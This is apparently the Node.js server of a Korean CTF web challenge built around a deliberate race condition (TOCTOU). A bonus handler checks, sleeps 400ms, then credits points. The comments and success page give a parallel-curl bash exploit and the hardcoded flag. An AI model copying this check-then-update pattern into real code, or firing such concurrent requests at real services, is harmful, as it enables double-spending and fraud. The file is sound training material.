'use strict';
// Web-08: Race Condition (TOCTOU) — 1000pts
// 카테고리: Web  /  난이도: Hard
//
// 취약점:
//   "출석 보너스" 지급 로직이 비원자적(non-atomic) 처리
//   Check(잔액확인) → await sleep(DB 시뮬레이션) → Update(차감/지급)
//   동시 요청이 sleep 구간에서 겹치면 TOCTOU 발생 → 중복 지급
//
// 풀이:
//   포인트 초기값: 60pt  /  플래그 구매 비용: 300pt
//   출석 보너스: 1회만 +80pt → 혼자로는 절대 300pt 불가
//
//   동시에 여러 POST /bonus 를 전송 → 모두 "아직 미수령" 상태를 읽음
//   → sleep 구간 동안 겹침 → 모두 보너스 지급
//   4개 동시: 60 + 80*4 = 380pt → /buy 에서 FLAG 획득
//
// 익스플로잇 예시 (bash):
//   for i in $(seq 1 6); do
//     curl -s -b "sid=YOURSID" -X POST http://localhost:3008/bonus &
//   done; wait
//   curl -s -b "sid=YOURSID" -X POST http://localhost:3008/buy

const http   = require('http');
const crypto = require('crypto');
const url    = require('url');
const PORT   = 3008;

process.env.WEB08_FLAG = process.env.WEB08_FLAG || 'FLAG{r4c3_c0nd1t10n_t0ctt0u_d0ubl3_sp3nd}';

/* ── 세션 스토어 (메모리) ── */
// key: sid  value: { balance, bonusClaimed, history[] }
const sessions = new Map();

function getSession(sid) {
  if (!sid || !sessions.has(sid)) return null;
  return sessions.get(sid);
}
function createSession() {
  const sid  = crypto.randomBytes(16).toString('hex');
  const data = {
    balance     : 60,
    bonusClaimed: false,
    history     : [{ type: 'init', delta: +60, note: '초기 지급 포인트', ts: now() }],
  };
  sessions.set(sid, data);
  return { sid, data };
}

/* ── 유틸 ── */
function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }
function now()     { return new Date().toLocaleTimeString('ko-KR'); }
function escHtml(s){ return String(s ?? '').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;'); }
function readBody(req) {
  return new Promise(r => {
    let b = '';
    req.on('data', c => { b += c; if (b.length > 2048) b = b.slice(0,2048); });
    req.on('end', () => r(b));
  });
}
function parseCookies(h) {
  const out = {};
  if (!h) return out;
  for (const p of h.split(';')) {
    const [k,...v] = p.trim().split('=');
    if (k) out[k.trim()] = v.join('=').trim();
  }
  return out;
}

/* ── CSS ── */
const CSS = `
  *,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
  body{font-family:'Segoe UI',monospace;background:#0d1117;color:#c9d1d9;padding:2rem}
  .wrap{max-width:680px;margin:0 auto}
  h1{color:#58a6ff;font-size:1.35rem;margin-bottom:.3rem}
  .sub{color:#8b949e;font-size:.82rem;margin-bottom:1.5rem}
  .card{background:#161b22;border:1px solid #30363d;border-radius:10px;padding:1.5rem;margin-bottom:1rem}
  .balance-box{display:flex;align-items:baseline;gap:.5rem}
  .balance-num{font-size:2.2rem;font-weight:700;color:#f0c060}
  .balance-unit{font-size:.9rem;color:#8b949e}
  .grid2{display:grid;grid-template-columns:1fr 1fr;gap:.8rem;margin-bottom:1rem}
  .shop-item{background:#0d1117;border:1px solid #30363d;border-radius:8px;padding:1.1rem;text-align:center}
  .item-icon{font-size:1.8rem;margin-bottom:.4rem}
  .item-name{font-size:.88rem;color:#c9d1d9;font-weight:700;margin-bottom:.3rem}
  .item-price{font-size:.8rem;color:#f0c060;margin-bottom:.8rem}
  .item-price span{font-weight:700}
  button{width:100%;padding:.45rem;border:none;border-radius:6px;font-weight:700;
         font-size:.82rem;cursor:pointer;transition:opacity .15s}
  .btn-yellow{background:#f0c060;color:#0d1117}
  .btn-green {background:#238636;color:#fff}
  .btn-red   {background:#30363d;color:#6e7681;cursor:not-allowed}
  button:not(.btn-red):hover{opacity:.85}
  .history{list-style:none;font-size:.78rem}
  .history li{display:flex;justify-content:space-between;padding:.3rem 0;
               border-bottom:1px solid #21262d;color:#8b949e}
  .history li:last-child{border-bottom:none}
  .plus{color:#3fb950}.minus{color:#f85149}
  code{background:#0d1117;padding:.15rem .45rem;border-radius:4px;
       color:#e3b341;font-family:monospace;font-size:.8rem;word-break:break-all}
  .hint-strip{border-left:3px solid #388bfd;padding:.6rem 1rem;
              background:#1c2333;border-radius:0 6px 6px 0;font-size:.8rem;
              color:#8b949e;line-height:1.9}
  .flag-box{border:1px solid rgba(63,185,80,.3);background:rgba(63,185,80,.06);
            border-radius:8px;padding:1rem 1.5rem}
  .flag-val{color:#58a6ff;font-size:1rem;word-break:break-all;margin-top:.4rem}
  .msg-ok {color:#3fb950;font-size:.85rem;margin-top:.6rem}
  .msg-err{color:#f85149;font-size:.85rem;margin-top:.6rem}
  pre{background:#0d1117;border:1px solid #21262d;border-radius:6px;
      padding:1rem;font-size:.78rem;color:#c9d1d9;white-space:pre-wrap;word-break:break-word}
`;

/* ── 메인 HTML 생성 ── */
function pageMain(sess, msg) {
  const { balance, bonusClaimed, history } = sess;
  const canBuy   = balance >= 300;
  const histRows = [...history].reverse().slice(0, 8).map(h => {
    const sign  = h.delta > 0 ? '+' : '';
    const cls   = h.delta > 0 ? 'plus' : 'minus';
    return `<li><span>${escHtml(h.note)}</span>
             <span><span class="${cls}">${sign}${h.delta}pt</span>
             &nbsp;<span style="color:#484f58">${h.ts}</span></span></li>`;
  }).join('');

  const msgHtml = msg
    ? `<p class="${msg.ok ? 'msg-ok' : 'msg-err'}">${escHtml(msg.text)}</p>`
    : '';

  return `<!DOCTYPE html><html lang="ko"><head><meta charset="UTF-8">
<title>포인트 상점 | Web-08</title><style>${CSS}</style></head>
<body><div class="wrap">
<h1>🏪 Web Hacking #08 — 포인트 상점</h1>
<p class="sub">포인트를 모아 특별한 아이템을 구매하세요.</p>

<div class="card">
  <p style="font-size:.78rem;color:#8b949e;margin-bottom:.5rem;">내 잔액</p>
  <div class="balance-box">
    <span class="balance-num">${balance}</span>
    <span class="balance-unit">pt</span>
  </div>
  ${msgHtml}
</div>

<div class="grid2">

  <!-- 출석 보너스 -->
  <div class="shop-item">
    <div class="item-icon">🎁</div>
    <div class="item-name">출석 보너스</div>
    <div class="item-price">+<span>80</span> pt</div>
    <form method="POST" action="/bonus">
      ${bonusClaimed
        ? `<button class="btn-red" disabled>이미 수령함</button>`
        : `<button class="btn-yellow" type="submit">수령하기</button>`}
    </form>
  </div>

  <!-- FLAG 구매 -->
  <div class="shop-item">
    <div class="item-icon">🚩</div>
    <div class="item-name">비밀 FLAG</div>
    <div class="item-price"><span>300</span> pt</div>
    <form method="POST" action="/buy">
      ${canBuy
        ? `<button class="btn-green" type="submit">구매하기</button>`
        : `<button class="btn-red" disabled>${balance}pt / 300pt</button>`}
    </form>
  </div>

</div>

<div class="card">
  <p style="font-size:.78rem;color:#8b949e;margin-bottom:.7rem;">최근 거래 내역</p>
  <ul class="history">${histRows || '<li style="color:#484f58">내역 없음</li>'}</ul>
</div>

<div class="card hint-strip">
  <strong style="color:#c9d1d9;">풀이 힌트</strong><br>
  출석 보너스는 1회만 수령할 수 있습니다... 정말 그럴까요?<br>
  서버가 "수령 여부를 확인"하고 "실제 지급"하는 사이에는 약간의 시간이 존재합니다.<br>
  <code>POST /bonus</code>를 <strong>동시에 여러 번</strong> 보내면 어떻게 될까요?<br><br>
  <strong style="color:#c9d1d9;">도구 예시:</strong><br>
  <code>curl / Python requests / Burp Suite Turbo Intruder</code>
</div>
</div></body></html>`;
}

/* ─────────────────────────────────────────────
   HTTP 서버
───────────────────────────────────────────── */
http.createServer(async (req, res) => {
  const { pathname } = url.parse(req.url);
  const cookies = parseCookies(req.headers.cookie);

  /* ── 세션 발급/복원 ── */
  let sid  = cookies.sid;
  let sess = getSession(sid);
  let isNew = false;
  if (!sess) {
    const created = createSession();
    sid  = created.sid;
    sess = created.data;
    isNew = true;
  }

  function setCookie() {
    return isNew ? `sid=${sid}; Path=/; HttpOnly` : null;
  }

  /* ── POST /bonus ── */
  if (req.method === 'POST' && pathname === '/bonus') {
    await readBody(req); // drain

    // ★ TOCTOU 취약점
    //   1) 수령 여부 확인 (Check)
    if (sess.bonusClaimed) {
      const headers = { 'Content-Type': 'text/html; charset=utf-8' };
      if (isNew) headers['Set-Cookie'] = setCookie();
      res.writeHead(200, headers);
      res.end(pageMain(sess, { ok: false, text: '❌ 이미 출석 보너스를 수령했습니다.' }));
      return;
    }

    //   2) DB 처리 시뮬레이션 (인위적 지연 — TOCTOU 윈도우)
    await sleep(400);   // ← 이 400ms 동안 다른 요청이 동시에 통과

    //   3) 지급 처리 (Update) — 경쟁 발생 시 중복 실행
    sess.bonusClaimed = true;
    sess.balance     += 80;
    sess.history.push({ type: 'bonus', delta: +80, note: '출석 보너스', ts: now() });

    const headers = { 'Content-Type': 'text/html; charset=utf-8' };
    if (isNew) headers['Set-Cookie'] = setCookie();
    res.writeHead(200, headers);
    res.end(pageMain(sess, { ok: true, text: '✅ 출석 보너스 80pt 가 지급되었습니다!' }));
    return;
  }

  /* ── POST /buy ── */
  if (req.method === 'POST' && pathname === '/buy') {
    await readBody(req);

    const headers = { 'Content-Type': 'text/html; charset=utf-8' };
    if (isNew) headers['Set-Cookie'] = setCookie();

    if (sess.balance < 300) {
      res.writeHead(200, headers);
      res.end(pageMain(sess, { ok: false, text: `❌ 포인트가 부족합니다. (현재: ${sess.balance}pt / 필요: 300pt)` }));
      return;
    }

    sess.balance -= 300;
    sess.history.push({ type: 'buy', delta: -300, note: 'FLAG 구매', ts: now() });

    res.writeHead(200, headers);
    res.end(`<!DOCTYPE html><html lang="ko"><head><meta charset="UTF-8">
<title>FLAG 획득! | Web-08</title><style>${CSS}</style></head>
<body><div class="wrap">
<h1 style="color:#3fb950">🎉 Race Condition 성공!</h1>
<p class="sub">비원자적 처리(non-atomic) 사이의 경쟁 조건을 이용해 포인트를 중복 획득했습니다.</p>

<div class="card">
  <p style="color:#8b949e;font-size:.85rem;margin-bottom:.8rem;">
    <code>bonusClaimed</code> 확인 → <strong>sleep(400ms)</strong> → 지급 처리<br>
    이 구간 사이에 동시 요청이 도착하면 모두 "미수령" 상태를 읽어 중복 지급됩니다.
  </p>
  <div class="flag-box">
    <div style="font-size:.78rem;color:#8b949e">FLAG</div>
    <div class="flag-val">${process.env.WEB08_FLAG}</div>
  </div>
</div>

<div class="card hint-strip">
  <strong style="color:#c9d1d9;">익스플로잇 예시 (bash)</strong><br><br>
  <pre># 쿠키에서 sid 값을 먼저 확인하세요
SID="여기에_자신의_sid"

# 동시에 6개 요청 전송
for i in $(seq 1 6); do
  curl -s -b "sid=$SID" -X POST http://localhost:3008/bonus &
done
wait

# 이후 FLAG 구매
curl -s -b "sid=$SID" -X POST http://localhost:3008/buy</pre>
</div>

<a href="/" style="color:#58a6ff;font-size:.85rem;">← 상점으로 돌아가기</a>
</div></body></html>`);
    return;
  }

  /* ── GET / ── */
  const headers = { 'Content-Type': 'text/html; charset=utf-8' };
  if (isNew) headers['Set-Cookie'] = setCookie();
  res.writeHead(200, headers);
  res.end(pageMain(sess, null));

}).listen(PORT, '0.0.0.0', () => {
  console.log(`[Web-08] Race Condition → http://localhost:${PORT}`);
});
